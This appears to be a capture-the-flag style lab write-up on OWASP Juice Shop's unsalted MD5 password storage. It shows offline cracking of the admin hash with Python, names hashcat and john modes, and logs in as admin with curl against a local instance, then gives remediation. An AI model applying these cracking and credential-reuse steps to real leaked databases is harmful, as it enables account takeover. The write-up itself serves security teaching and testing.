# A04 — Cryptographic Failures

> Passwords are stored as plain, unsalted MD5 — so a stolen hash reverses to the real password in a single line of code.

| | |
|---|---|
| **OWASP Top 10:2025** | A04 — Cryptographic Failures |
| **Juice Shop challenge(s)** | User Credentials (⭐⭐⭐⭐), Login Admin (⭐⭐) |
| **Vulnerability class** | Weak password storage (fast, unsalted hash) |
| **Tool used** | `python3` (`hashlib`) — also auto-cracked by `sqlmap` in [A05](A05-injection.md) |
| **Target** | OWASP Juice Shop v20.5.0 @ `http://localhost:3000` |
| **Attacker box** | WSL Ubuntu 26.04 — see [SETUP.md](SETUP.md) |

## 1. Background
Cryptographic Failures cover weak or misused crypto — here, the password store. A secure store uses a **slow, salted, memory-hard** hash (bcrypt/scrypt/Argon2) so a stolen database is still expensive to crack. Juice Shop uses **unsalted MD5**: fast to compute and identical for identical passwords, so a leaked hash is reversed instantly with a dictionary or rainbow table.

## 2. Prerequisites
- A dump of the `Users` table (emails + password hashes) from the SQL injection in [A05](A05-injection.md).
- `python3` (built into WSL).

## 3. Reconnaissance — how you recognize it
Look at a stored hash:
```
admin@juice-sh.op   ->   0192023a7bbd73250516f069df18b500
```
- **32 hex characters** = a 128-bit digest ⇒ MD5 (or NTLM; for a web password column, MD5 is the obvious bet).
- There is **no separate salt column** — the row stores only the digest. Same password → same hash everywhere, which is exactly what rainbow tables exploit.

## 4. Exploitation — step by step

### Step 1 — Get the hashes
Dump them with sqlmap ([A05](A05-injection.md)). The admin row:
```
email: admin@juice-sh.op   password(hash): 0192023a7bbd73250516f069df18b500
```

### Step 2 — Reverse the hash locally (offline, no server contact)
Because it's unsalted, we just hash a guess and compare:
```bash
python3 - <<'PY'
import hashlib
stored = "0192023a7bbd73250516f069df18b500"   # admin@juice-sh.op
guess  = "admin123"
print("stored hash (unsalted MD5):", stored)
print("md5('%s'):" % guess, hashlib.md5(guess.encode()).hexdigest())
print("MATCH ->", hashlib.md5(guess.encode()).hexdigest() == stored)
PY
```
Output:
```
stored hash (unsalted MD5): 0192023a7bbd73250516f069df18b500
md5('admin123'): 0192023a7bbd73250516f069df18b500
MATCH -> True
```
The stored hash **is** `md5("admin123")` — password recovered. (For an unknown password you'd run a wordlist, e.g. `hashcat -m 0` / `john --format=raw-md5`, against the dumped hashes; MD5 cracks at billions/sec.)

### Step 3 — Scale it to the whole dump
sqlmap's built-in cracker did exactly this during the dump in [A05](A05-injection.md) and recovered multiple passwords automatically:
```
admin@juice-sh.op      -> admin123
demo                   -> demo
ethereum@juice-sh.op   -> private
```

### Step 4 — Use the recovered credential
Log in with the cracked password to confirm it's real:
```bash
curl -s -X POST http://localhost:3000/rest/user/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin@juice-sh.op","password":"admin123"}' \
  | python3 -c 'import sys,json;print("role:",__import__("json").loads(__import__("base64").urlsafe_b64decode(json.load(sys.stdin)["authentication"]["token"].split(".")[1]+"=="))["data"]["role"])'
# -> role: admin
```

## 5. Proof it worked
Submitting the recovered credentials solves **User Credentials**; logging in as admin feeds **Login Admin**.
```bash
curl -s http://localhost:3000/api/Challenges/ \
  | python3 -c 'import sys,json;print([c["name"] for c in json.load(sys.stdin)["data"] if c["solved"] and c["name"] in ("User Credentials","Login Admin")])'
```

## Screenshot
![A04 — unsalted MD5 reverses to admin123](../screenshots/a04-cli.png)

## 6. Root cause
The app hashes passwords with `MD5(password)` — no salt, no key-stretching. MD5 is cryptographically broken and fast, so the hash offers essentially no protection once the database is read.

## 7. Impact
A single SQLi (or any DB read) leads straight to **plaintext passwords for every user**, including admin — enabling full account takeover and credential-stuffing against other sites where users reused the password.

## 8. Remediation
- Store passwords with **Argon2id** (or bcrypt/scrypt) — slow, memory-hard, with a unique per-user salt and a tuned work factor.
- Add a server-side **pepper** kept outside the database.
- Migrate legacy MD5 hashes by re-hashing on next login; never emit password hashes through any API.

## References
- OWASP Top 10: A02/A04 Cryptographic Failures
- OWASP Password Storage Cheat Sheet; CWE-916: Weak Hash
